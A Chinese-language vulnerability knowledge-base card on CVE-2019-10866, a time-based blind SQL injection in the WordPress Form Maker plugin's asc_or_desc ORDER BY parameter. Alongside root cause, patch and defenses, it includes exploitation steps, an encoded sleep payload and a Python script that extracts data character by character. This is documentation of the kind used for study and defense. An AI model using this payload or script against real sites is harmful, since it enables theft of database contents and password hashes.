---
id: web-generic-sqli-wordpress-form-maker-asc-or-desc-orderby-time-blind
title: WordPress Form Maker 1.13.3（CVE-2019-10866）ORDER BY 时间盲注：asc_or_desc 经 stripslashes+esc_html 后直接拼入 ORDER BY，括号/逗号/子查询未被过滤，CASE WHEN + sleep 提取 user()；1.13.4 限制 desc/asc 修复
type: scenario
domain: web
path: web/generic/sqli
technique: wordpress-form-maker-asc-or-desc-orderby-time-blind-sqli
tags:
- sqli
- wordpress
- plugin
- order-by
- time-blind
- php
- esc-html
- cve-2019-10866
cve:
- CVE-2019-10866
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
affected_versions: Form Maker 1.13.3（原文：1.13.4 修复）
verification:
  verified_by: V1298
  verified_at: '2026-12-15T08:13:35+08:00'
  notes: 已对照原文全文与18张图核对：图04/10/15 显示 display() 与 get_labels_parameters 第133行 get('asc_or_desc','desc')、第161-162行 ORDER BY 拼接与第164-165行 display_name/user_email 分支同样拼 asc_or_desc；图08-09 WDW_FM_Library::get(367)与 validate_data(395) stripslashes+esc_html；图11-12 esc_html(4348) 走 _wp_specialchars(ENT_QUOTES) 仅处理 & < > " '；图05-06 form_maker.php:502→execute()(93)→$this->$task($id)；图14 311-312行 $query/$wpdb->get_results；图13 mysql sleep(5)=5.01s vs 0.00s；图02 脚本跑出 root@localhost；图18 1.13.4 三元限制 desc/asc；均与卡一致；CVE-2019-10866 与 affected_versions『Form Maker 1.13.3（原文：1.13.4 修复）』与原文标题/补丁一致且卡内已设置，保留。dedup 仅自匹配，其余 5 个相关卡为不同 WordPress 插件/参数/根因非同链，dedup_review 成立；无 sources；domain=web=path 首段；无赛事名；未复跑。
url: /docs/web/generic/sqli/web-generic-sqli-wordpress-form-maker-asc-or-desc-orderby-time-blind/
draft: false
kb_aliases:
- CVE-2019-10866
- Form Maker SQL 注入
- asc_or_desc 注入
- WordPress 插件 order by 注入
- get_labels_parameters SQLi
- WDW_FM_Library validate_data
- esc_html 不是 SQL 转义
- ORDER BY 条件 sleep 盲注
---

## 一句话结论

WordPress 插件 Form Maker 1.13.3 的 `admin.php?page=submissions_fm&task=display&order_by=group_id&asc_or_desc=...` 中，`asc_or_desc` 经 `WDW_FM_Library::get()` → `validate_data()` 只做 `stripslashes()` 和 `esc_html()`（把 `& < > " '` 转 HTML 实体，不处理括号、逗号、空白、字母和 `;`），随后在 `FMModelSubmissions_fm::get_labels_parameters` 里被直接拼成 `' ORDER BY ' . $order_by . ' ' . $asc_or_desc` 并进入 `$wpdb->get_results($query) . ' LIMIT ...'`；用逗号追加第二个排序表达式 `,(case when (select ascii(substring(user(),1,1)))=114 then (select sleep(5) from wp_users limit 1) else 2 end) asc;` 即可做条件时间盲注，1.13.4 把该参数限制为只取 `desc`/`asc` 修复。

## 原理

- **入口与调度**：`admin.php?page=submissions_fm` 触发插件 `form-maker.php:502` 的 `WDFM->form_maker()`，实例化 `FMControllerSubmissions_fm` 并 `execute()`（`admin/controllers/Submissions_fm.php:93`）；`execute()` 取 `task=display`、`current_id=2`（`$id=(int)get('current_id')`）后 `$this->$task($id)` 动态调用 `display()`；`display()`（186 行）调用 model 的 `get_labels_parameters($id, ...)`。
- **参数获取**：`FMModelSubmissions_fm::get_labels_parameters`（`admin/models/Submissions_fm.php:93`）第 133 行 `$asc_or_desc = WDW_FM_Library(self::PLUGIN)->get('asc_or_desc', 'desc')`。`WDW_FM_Library::get`（`framework/WDW_FM_Library.php:367`）按 GET→POST→REQUEST→默认值取 `$_GET[$key]`，再调用静态 `validate_data(&$value, $esc_html=true)`。
- **过滤只有 HTML 层**：`validate_data` 第 395 行 `$value = stripslashes($value);`，随后 `esc_html($value)`；`esc_html`（`wp-includes/formatting.php:4348`）执行 `wp_check_invalid_utf8` + `_wp_specialchars($safe_text, ENT_QUOTES)`，只把 `&`、`<`、`>`、`"`、`'` 转成 HTML 实体。而本注入不需要引号/尖括号/与号，`(` `)` `,` 空格 `substring`/`case`/`sleep` 字母都原样保留——esc_html 并不是 SQL 转义。
- **拼接点**：`get_labels_parameters` 第 161 行 `if ($order_by == 'group_id' or $order_by == 'date' or $order_by == 'ip') { $orderby = ' ORDER BY ' . $order_by . ' ' . $asc_or_desc . ''; }`；把 `order_by` 设为 `group_id` 即命中分支，`$asc_or_desc` 无过滤拼进 `ORDER BY` 之后。第 311 行 `$query = $join . ' ' . $orderby . ' LIMIT ' . $page_num . ',' . $per_num;`、312 行 `$results = $wpdb->get_results($query);` 执行。原文数据库日志：`SELECT distinct group_id FROM wp_formmaker_submits WHERE form_id=2 ORDER BY group_id ,(case when (select ascii(substring(user(),1,1)))=114 then (select sleep(5) from wp_users limit 1) else 2 end) asc;`。
- **为什么盲注成立**：ORDER BY 允许逗号分隔多个排序键，追加 `,(case when 条件 then (select sleep(5) from wp_users limit 1) else 2 end) asc` 后，条件为真时子查询 `sleep(5)` 被执行，响应延迟约 5 秒；为假则立即返回，从而按字符逐位提取 `user()`（原文脚本遍历 ASCII 32–126，取到 `root@localhost`）。`sleep` 需要 `wp_users` 有行（`limit 1` 触发子查询求值）。
- **修复**：1.13.4 在 `Submissions_fm.php:133` 改为 `$asc_or_desc = (WDW_FM_Library(self::PLUGIN)->get('asc_or_desc', 'desc') == 'desc' ? 'desc' : 'asc');`，只允许 desc/asc 两值。

## 触发条件

- 安装了 Form Maker 1.13.3（1.13.4 修复）且有漏洞的 `get_labels_parameters` 拼接路径；WordPress 后台可达（admin.php 路由）。
- 需要已登录的 WordPress 管理员权限（`admin.php` 入口要求 `manage_options` / 相应 capability；原文用 admin/admin 登录后带 Cookie 打）。
- 数据库为 MySQL/MariaDB，`wp_users` 等表存在可让子查询求值；`order_by=group_id`（或 date/ip）命中拼接分支；`page=submissions_fm&task=display` 能走到 display。
- 时间盲注需要响应时间可观测。

## 利用步骤

1. 登录 WordPress 后台（管理员），确认 Form Maker 版本 1.13.3、`page=submissions_fm&task=display` 可访问。
2. 访问/POST 构造：`/wp-admin/admin.php?page=submissions_fm&task=display&current_id=2&order_by=group_id&asc_or_desc=,<payload> asc%3b`（`+` 表空格）。
3. 条件时间盲注 payload：`asc_or_desc=,(case+when+(select+ascii(substring(user(),1,1)))%3d114+then+(select+sleep(5)+from+wp_users+limit+1)+else+2+end)+asc%3b`；真则延迟 5 秒。
4. 写自动化脚本（原文改自 exploit-db 46958）：登录后逐位 `length=1..`、`ascii 32..126` 发送 payload 并测响应时间，≥ 设定秒数（原文 TIME=3/5）即命中该字符，拼接得到 `user()` → `root@localhost`。
5. 同法可盲注数据库名、表名、wp_users 密码哈希等；也可把 `case when` 换成其他布尔条件。
6. 补丁对照：1.13.4 把 `asc_or_desc` 限定 desc/asc 后该注入失效。

## PoC

```python
# 原文盲注脚本核心（admin 登录后逐字符 sleep 判定；改动自 exploit-db 46958）
vul_url = "http://127.0.0.1/wp-admin/admin.php?page=submissions_fm&task=display&current_id=2&order_by=group_id&asc_or_desc="
TIME = 3
def attack():
    length, data, flag = 1, "", True
    while flag:
        flag = False
        for ascii in range(32, 127):
            start = time.time()
            payload = vul_url + f",(case+when+(select+ascii(substring(user(),{length},1)))%3d{ascii}+then+(select+sleep({TIME})+from+wp_users+limit+1)+else+2+end)+asc%3b"
            requests.get(payload)   # 用已登录 Session
            if time.time() - start >= TIME:
                flag = True
                data += chr(ascii)
                length += 1
                break
        print(data)
```

```text
# 数据库日志里实际执行的语句
SELECT distinct group_id FROM wp_formmaker_submits WHERE form_id=2
ORDER BY group_id ,(case when (select ascii(substring(user(),1,1)))=114
then (select sleep(5) from wp_users limit 1) else 2 end) asc;
```

说明：PoC 摘自原文 POC/Python 脚本（原文为登录 admin/admin 的完整 requests 会话），未复跑；payload 中间的空格以 `+` 表示，`%3b` 为分号。

## 变体与关联

- 变体：`order_by` 还可取 `date`/`ip`（同分支）、`display_name`/`user_email`（另一分支拼 `ORDER BY (SELECT ... FROM wp_users WHERE ID=user_id_wd) ...`，同样带 `$asc_or_desc`），均可注入。
- 变体：同类「过滤只做 HTML 转义（esc_html/h()/htmlspecialchars）当 SQL 过滤」的 PHP CMS 注入普遍存在；ORDER BY 位置无引号包裹，可用逗号追加表达式、`CASE WHEN` + 子查询做布尔/时间盲注或报错注入。
- 关联：[[web-generic-sqli-craft-commerce-sort-orderby-time-blind]]、[[web-generic-sqli-fastcms-article-list-orderby-injection]]、[[web-generic-sqli-filepress-order-orderby-time-blind]]、[[web-generic-sqli-mcms-mdiy-dict-orderby-injection]]（同类 order by/sort 参数 SQLi）、[[web-generic-sqli-geo-my-wordpress-boundary-time-blind]]（WordPress 相关时间盲注）。
- 边界：非管理员无法访问 admin.php 路由；插件被禁用/更新到 1.13.4+；`wp_users` 为空导致子查询不被求值；ORDER BY 内子查询被驱动限制（MySQL 旧版可用）时可能失败。

## 检测与防御

- 检测：请求 `asc_or_desc` 出现括号/逗号/分号/sleep/substring/case 等特征；WordPress 后台参数 `order_by` 与 `asc_or_desc` 的异常组合；响应时间周期性出现 max(sleep) 级延迟（时间盲注）。
- 防御：对排序方向做白名单（只允许 asc/desc，如 1.13.4 补丁），排序字段做白名单枚举；SQL 用预处理/绑定而非拼接；`esc_html`/`htmlspecialchars` 只防 XSS，不能当 SQL 过滤；升级插件并及时清理未用插件；最小权限运行 DB 用户，记录后台 SQL 审计日志；对登录后台的异常会话限速监控。
